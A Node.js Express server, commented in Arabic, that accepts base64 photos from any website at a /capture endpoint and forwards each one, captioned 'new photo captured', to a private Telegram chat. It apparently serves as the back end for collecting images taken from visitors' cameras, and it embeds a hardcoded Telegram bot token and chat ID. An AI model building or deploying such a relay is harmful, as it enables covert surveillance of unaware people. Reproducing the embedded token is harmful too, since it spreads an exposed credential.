// استيراد المكتبات اللازمة
const express = require('express');
const bodyParser = require('body-parser');
const axios = require('axios');
const cors = require('cors');
const FormData = require('form-data');

// إعدادات الخادم
const app = express();
const port = 3000; // يمكنك تغيير هذا الرقم إذا لزم الأمر

// ==== تم وضع بياناتك هنا ====
const BOT_TOKEN = '7975094457:AAFePeOzl77fSFpHtZnDsoS274H3m6sEM6Y';
const CHAT_ID = '995305742';
// ===========================

// إعدادات وسيطة
app.use(cors()); // للسماح بالطلبات من أي مكان
app.use(bodyParser.json({ limit: '10mb' })); // لزيادة حد حجم الطلب لاستيعاب الصورة

// نقطة النهاية (Endpoint) الرئيسية لاستقبال الصورة
app.post('/capture', async (req, res) => {
    try {
        const { image } = req.body;

        if (!image) {
            return res.status(400).send({ message: 'لم يتم إرسال أي صورة.' });
        }

        // تحويل الصورة من صيغة Base64 إلى بيانات ثنائية (Buffer)
        const base64Data = image.replace(/^data:image\/jpeg;base64,/, "");
        const imageBuffer = Buffer.from(base64Data, 'base64');

        // استخدام FormData لإرسال الصورة كملف إلى تليجرام
        const formData = new FormData();
        formData.append('chat_id', CHAT_ID);
        formData.append('photo', imageBuffer, { filename: 'capture.jpg' });
        formData.append('caption', `صورة جديدة تم التقاطها!\nالتاريخ: ${new Date().toLocaleString('ar-EG')}`);

        const telegramApiUrl = `https://api.telegram.org/bot${BOT_TOKEN}/sendPhoto`;

        // إرسال الطلب إلى واجهة تليجرام
        await axios.post(telegramApiUrl, formData, {
            headers: formData.getHeaders( )
        });

        console.log('تم إرسال الصورة بنجاح إلى تليجرام.');
        res.status(200).send({ message: 'تم إرسال الصورة بنجاح.' });

    } catch (error) {
        console.error('حدث خطأ:', error.response ? error.response.data : error.message);
        res.status(500).send({ message: 'فشل إرسال الصورة.' });
    }
});

// تشغيل الخادم
app.listen(port, () => {
    console.log(`الخادم يعمل وجاهز لاستقبال الطلبات على المنفذ ${port}`);
});
